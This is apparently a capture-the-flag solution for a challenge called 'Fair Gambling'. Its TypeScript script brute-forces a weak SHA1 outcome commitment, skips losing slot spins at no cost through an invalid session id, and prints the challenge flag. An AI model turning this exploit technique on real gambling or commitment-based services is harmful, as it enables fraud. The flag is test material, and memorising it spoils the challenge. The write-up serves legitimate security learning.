- solved by @Cooku222

solve.ts
```
// Exploit for "Fair Gambling" — Brunnerne Inc.
//
// Vulnerability:
//   1. The pre-spin commitment hash is SHA1(emoji+emoji+emoji) with only
//      7 possible symbols => 343 possible plaintexts. Trivially brute-forceable
//      client-side, so the outcome is known BEFORE deciding whether to spin.
//   2. Submitting an invalid `sid` doesn't cost anything — the server just
//      discards the prepared spin and hands out a fresh one for free.
//
// Exploit: peek at every prepared spin via its hash. Only ever submit spins
// that are winning triples; discard every loss for free. Every paid spin is
// then a guaranteed win, so `winStreak` never resets and the 3x multiplier
// compounds exponentially — a handful of wins blows past $1,000,000.
//
// Usage:  bun run solve.ts [http://localhost:3000]

const HOST = process.argv[2] ?? "http://localhost:3000";
const WS_HOST = HOST.replace(/^http/, "ws");

async function sha1(value: string): Promise<string> {
  const bytes = new TextEncoder().encode(value);
  const digest = await crypto.subtle.digest("SHA-1", bytes);
  return [...new Uint8Array(digest)]
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
}

// Brute-force the 3-symbol plaintext behind a given hash.
async function bruteForce(hash: string, alphabet: string[]): Promise<string[] | null> {
  for (const a of alphabet) {
    for (const b of alphabet) {
      for (const c of alphabet) {
        if ((await sha1(a + b + c)) === hash) return [a, b, c];
      }
    }
  }
  return null;
}

async function main() {
  // Grab a session cookie the same way a browser would.
  const res = await fetch(HOST + "/");
  const setCookie = res.headers.get("set-cookie") ?? "";
  const cookie = setCookie.split(";")[0];
  console.log("Session cookie:", cookie);

  const ws = new WebSocket(WS_HOST + "/ws", {
    headers: { Cookie: cookie },
  } as any);

  let alphabet: string[] = [];
  let flagCost = Infinity;
  let spins = 0;

  async function handleNext(next: { sid: string; hash: string }) {
    const guess = await bruteForce(next.hash, alphabet);
    const isWin = !!guess && guess[0] === guess[1] && guess[1] === guess[2];

    if (isWin) {
      spins++;
      ws.send(JSON.stringify({ type: "spin", sid: next.sid }));
    } else {
      // Free discard: any sid the server doesn't recognize as ours works.
      ws.send(JSON.stringify({ type: "spin", sid: "discard-me" }));
    }
  }

  ws.onopen = () => console.log("connected");

  ws.onmessage = async (ev) => {
    const msg = JSON.parse(String(ev.data));

    switch (msg.type) {
      case "state": {
        alphabet = msg.symbols.map((s: any) => s.emoji);
        flagCost = msg.flagCost;
        console.log(`starting cash: $${msg.cash}, flag costs $${flagCost}`);
        await handleNext(msg.next);
        break;
      }
      case "spin": {
        if (msg.status === "revealed") {
          console.log(
            `[spin ${spins}] won $${msg.result.win} (streak ${msg.streak}) -> cash $${msg.cash}`
          );
          if (msg.cash >= flagCost) {
            ws.send(JSON.stringify({ type: "redeem" }));
          } else {
            await handleNext(msg.next);
          }
        } else {
          // "discarded" or "rejected" — just move on to the next prepared spin.
          await handleNext(msg.next);
        }
        break;
      }
      case "flag": {
        console.log("\n🚩 FLAG:", msg.flag);
        ws.close();
        break;
      }
      case "error": {
        console.error("server error:", msg.message);
        break;
      }
    }
  };

  ws.onerror = (e) => console.error("ws error", e);
}

main();
```

![images](../../images/Fair-Gambling.jpg)

- Flag: `brunner{l3ts_g0_g4mbl1ng}`
